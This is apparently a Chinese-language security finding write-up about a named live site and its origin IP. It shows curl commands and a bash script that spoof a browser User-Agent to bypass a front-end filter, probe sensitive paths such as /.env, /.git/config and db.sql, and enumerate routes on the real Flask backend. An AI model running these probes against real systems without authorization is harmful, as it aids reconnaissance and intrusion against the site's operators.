# gpt.how2cs.cn 源站前置防护按 User-Agent 分流：curl UA 伪成功，伪造浏览器 UA 单行绕过并暴露真实 Flask 后端与路由存在性

## 一、前置条件
- 目标：gpt.how2cs.cn，源站 81.71.137.211:443
- 工具：curl 8.x；**必须 `--noproxy '*'` 直连**（本机/平台 mitm 代理会改写响应体或 TLS EOF → 假阴性）
- 零凭据：全程无需账号 / Cookie / Token
- 两组变量（curl 默认 UA / Chrome UA）必须都跑，缺一组必误判；串行执行

## 二、复现步骤

### 步骤 1：基线——curl 默认 UA，任意路径统一"伪成功"
```bash
curl -sS -k --noproxy '*' -i --max-time 10 -H 'Host: gpt.how2cs.cn' https://81.71.137.211/.env
```
响应（对**所有**路径恒定）：
```
HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)
Content-Type: application/octet-stream
Content-Length: 16

{"success":true}
```
同批被伪成功的路径（全部 200 / 16B，逐字节一致）：
`/.env`、`/.env.local`、`/.env.production`、`/.git/config`、`/.git/HEAD`、`/config.js`、`/package.json`、`/backup.zip`、`/www.zip`、`/db.sql`、`/export.sql`、`/api/.env`、`/server/.env`、`/.svn/entries`、`/next.config.js`、`/node_modules/.package-lock.json`

对照随机不存在路径：
```bash
curl -sS -k --noproxy '*' -i --max-time 10 -H 'Host: gpt.how2cs.cn' https://81.71.137.211/zzq-random-9911
# → 与 /.env 完全相同：200 / 16B / {"success":true}
```

### 步骤 2：仅替换 UA → 穿透前置层，命中真实 Flask 后端
```bash
curl -sS -k --noproxy '*' --max-time 10 --resolve gpt.how2cs.cn:443:81.71.137.211 \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36' \
  https://gpt.how2cs.cn/api/order/prices
```
响应：
```
HTTP/1.1 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Content-Length: 207

<!doctype html><html lang=en><title>404 Not Found</title><h1>Not Found</h1><p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
```
Flask/Werkzeug 默认 404 页 = 真实后端框架指纹 + 真实路由判定（404=路由不存在）。该姿势可直接做全路由存在性枚举。

### 步骤 3：变量隔离（排除编码 / 方法 / 路径干扰）
- 保持 curl UA、仅加 `-H 'Accept-Encoding: identity'` → 仍 `{"success":true}`（排除编码）
- curl UA 下 GET / POST / OPTIONS → 均 200 `{"success":true}`（排除方法）
- 结论：判定因子 = **User-Agent**，绕过成本 = 一行请求头

### 步骤 4：同源代码佐证（可选）
testgpt.how2cs.cn（43.136.58.156）：
- `/api/admin/login` → 401 `{"error":"登录错误"}`，与源站一致 → 同一套后端代码
- 其余路径 Flask 原生 404；`/console`、`/__debugger__` 均 404 → 未开 Werkzeug debugger

## 三、判据（为什么这是"前置层伪造"而不是文件泄露）
1. 随机不存在路径与敏感路径响应逐字节相同（200 / 16B / {"success":true}）⇒ 前置层 catch-all 兜底伪造，排除 .env/.git 真实存在。
2. 唯一变量 UA 切换后，同一 URL 从"200 伪成功"变为"Flask 404" ⇒ 前置防护按 UA 分流且可单行绕过；绕过前根本看不到真实后端。
3. 伪成功响应污染安全测试与监控：404/拦截被伪装成 200 成功，既易误报"敏感文件泄露"，也会漏报真实暴露面。

## 四、失败 / 行为差异时的常见原因
- 走了代理（未 `--noproxy '*'`）：响应被改写或 TLS EOF，全部结论作废——本类目标最常见的假阴性来源。
- 未带 Host/SNI：可能打到默认 vhost，或落回伪成功层 / 别的站点。
- 只做一组变量：用 curl UA 见 200 就误报"泄露"；用浏览器 UA 见 404 就误判"无暴露"。两组对照才能定性。
- 换 UA 后仍伪成功：说明该实例判定维度不同（IP / Referer / Cookie 等），需重做变量矩阵。

## 五、一键复核脚本（bash）
```bash
#!/usr/bin/env bash
H=gpt.how2cs.cn; IP=81.71.137.211
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'
C=(curl -sS -k --noproxy '*' --max-time 10 --resolve "$H:443:$IP" -o /dev/null -w '%{http_code} %{size_download}\n')
R="zzq-random-$RANDOM$RANDOM"
echo "[-] curl UA   /$R : $( "${C[@]}" "https://$H/$R" )"
echo "[+] Chrome UA /api/order/prices : $( "${C[@]}" -A "$UA" "https://$H/api/order/prices" )"
# 期望：第一行 200 16（伪成功）；第二行 404 207（Flask 原生页 = 绕过成立）
```